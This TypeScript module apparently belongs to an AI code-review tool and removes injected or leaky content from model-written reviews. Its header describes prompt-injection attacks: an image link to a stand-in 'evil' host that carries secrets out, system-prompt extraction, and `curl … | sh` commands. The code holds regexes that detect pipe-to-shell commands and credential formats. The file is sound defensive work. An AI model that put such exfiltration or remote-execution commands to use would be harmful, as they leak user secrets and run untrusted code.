/* Output guard — the last line of defence after the prompt: whatever got past
   INJECTION_GUARD and the skill check, the review TEXT is checked before anyone
   sees it (studio UI, GitHub comment from CI). Pure and deterministic: it removes
   what an injected review would use to do harm, keeps everything else.

   - external_image: markdown / HTML images to a URL. GitHub renders them, so the
     image URL can carry data out (`![x](https://evil/?d=<secret>)`). Plain links
     are kept: they need a click.
   - prompt_leak: a long verbatim run of the system prompt (agent prompt +
     language rule + injection guard) — "print your system prompt" attacks.
   - remote_exec: a pipe-to-shell command (`curl … | sh`) in the summary or a
     suggestion. Rationales may quote such code from the diff, so they are left.
   - secret: well-known credential formats, redacted to their prefix. A finding
     about a committed key stays useful without repeating the key. */
import type { Finding, Review } from '@devdigest/shared';

export type OutputLeakKind = 'external_image' | 'prompt_leak' | 'remote_exec' | 'secret';

export interface OutputGuardHit {
  kind: OutputLeakKind;
  /** Where it was: `summary`, or `<finding title> · rationale|suggestion|title`. */
  where: string;
}

export interface OutputGuardResult {
  review: Review;
  hits: OutputGuardHit[];
}

/** Words in a row that must match the system prompt to count as a leak. */
export const PROMPT_LEAK_MIN_WORDS = 12;

export const REMOVED = {
  image: '[image removed by DevDigest]',
  promptLeak: '[removed by DevDigest: this text repeated the reviewer’s instructions]',
  command: '[pipe-to-shell command removed by DevDigest]',
} as const;

const IMAGE_MD = /!\[[^\]\n]*\]\(\s*<?(?:https?:)?\/\/[^)\n]*\)/gi;
const IMAGE_HTML = /<img\b[^>]*>/gi;
const PIPE_TO_SHELL = /\b(?:curl|wget)\b[^\n|`]*\|\s*(?:sudo\s+)?(?:ba|z)?sh\b/gi;

const SECRETS: readonly RegExp[] = [
  /\b(sk-(?:or-v1-|ant-|proj-)?)[A-Za-z0-9_-]{20,}/g,
  /\b(sk_live_|rk_live_)[A-Za-z0-9]{16,}/g,
  /\b(ghp_|gho_|ghs_|ghu_|github_pat_)[A-Za-z0-9_]{20,}/g,
  /\b(AKIA)[0-9A-Z]{16}\b/g,
  /\b(xox[abprs]-)[A-Za-z0-9-]{10,}/g,
  /(-----BEGIN [A-Z ]*PRIVATE KEY-----)[\s\S]*?(?:-----END [A-Z ]*PRIVATE KEY-----|$)/g,
];

const words = (text: string) => text.toLowerCase().match(/[\p{L}\p{N}]+/gu) ?? [];

/** Every run of PROMPT_LEAK_MIN_WORDS consecutive words of the prompt. */
function promptShingles(prompt: string): Set<string> {
  const w = words(prompt);
  const out = new Set<string>();
  for (let i = 0; i + PROMPT_LEAK_MIN_WORDS <= w.length; i++) {
    out.add(w.slice(i, i + PROMPT_LEAK_MIN_WORDS).join(' '));
  }
  return out;
}

function leaksPrompt(text: string, shingles: Set<string>): boolean {
  if (shingles.size === 0) return false;
  const w = words(text);
  for (let i = 0; i + PROMPT_LEAK_MIN_WORDS <= w.length; i++) {
    if (shingles.has(w.slice(i, i + PROMPT_LEAK_MIN_WORDS).join(' '))) return true;
  }
  return false;
}

interface FieldRules {
  /** Pipe-to-shell is only removed where the model RECOMMENDS (summary, suggestion). */
  commands: boolean;
}

function cleanText(
  text: string,
  where: string,
  rules: FieldRules,
  shingles: Set<string>,
  hits: OutputGuardHit[],
): string {
  if (leaksPrompt(text, shingles)) {
    hits.push({ kind: 'prompt_leak', where });
    return REMOVED.promptLeak;
  }
  let out = text;
  const redact = (re: RegExp, kind: OutputLeakKind, by: (m: string, p1?: string) => string) => {
    let hit = false;
    out = out.replace(re, (m: string, p1?: string) => {
      hit = true;
      return by(m, typeof p1 === 'string' ? p1 : undefined);
    });
    if (hit) hits.push({ kind, where });
  };
  redact(IMAGE_MD, 'external_image', () => REMOVED.image);
  redact(IMAGE_HTML, 'external_image', () => REMOVED.image);
  if (rules.commands) redact(PIPE_TO_SHELL, 'remote_exec', () => REMOVED.command);
  for (const re of SECRETS) redact(re, 'secret', (_m, prefix) => `${prefix ?? ''}…[redacted]`);
  return out;
}

function cleanFinding(f: Finding, shingles: Set<string>, hits: OutputGuardHit[]): Finding {
  // The label goes to the run log and the trace, so it is built from the CLEANED
  // title: a key or a prompt dump in the title must not reach them either.
  const titleHits: OutputGuardHit[] = [];
  const title = cleanText(f.title, 'title', { commands: false }, shingles, titleHits);
  const label = title.slice(0, 60);
  for (const h of titleHits) hits.push({ ...h, where: `${label} · title` });
  const rationale = cleanText(f.rationale, `${label} · rationale`, { commands: false }, shingles, hits);
  const suggestion =
    f.suggestion == null
      ? f.suggestion
      : cleanText(f.suggestion, `${label} · suggestion`, { commands: true }, shingles, hits);
  return { ...f, title, rationale, suggestion };
}

/**
 * Check a review's text before it is shown or posted. Returns the cleaned review
 * (structure, ids, lines and severities untouched) and what was removed.
 * `systemPrompt` = the full system message the model got.
 */
export function guardReviewOutput(review: Review, opts: { systemPrompt: string }): OutputGuardResult {
  const shingles = promptShingles(opts.systemPrompt);
  const hits: OutputGuardHit[] = [];
  const summary = cleanText(review.summary, 'summary', { commands: true }, shingles, hits);
  const findings = review.findings.map((f) => cleanFinding(f, shingles, hits));
  return { review: { ...review, summary, findings }, hits };
}

/** One line for the run log, e.g. "external_image ×2 (summary), secret (Hardcoded key · rationale)". */
export function describeGuardHits(hits: OutputGuardHit[]): string {
  const groups = new Map<OutputLeakKind, string[]>();
  for (const h of hits) groups.set(h.kind, [...(groups.get(h.kind) ?? []), h.where]);
  return [...groups.entries()]
    .map(([kind, where]) => `${kind}${where.length > 1 ? ` ×${where.length}` : ''} (${[...new Set(where)].join('; ')})`)
    .join(', ');
}
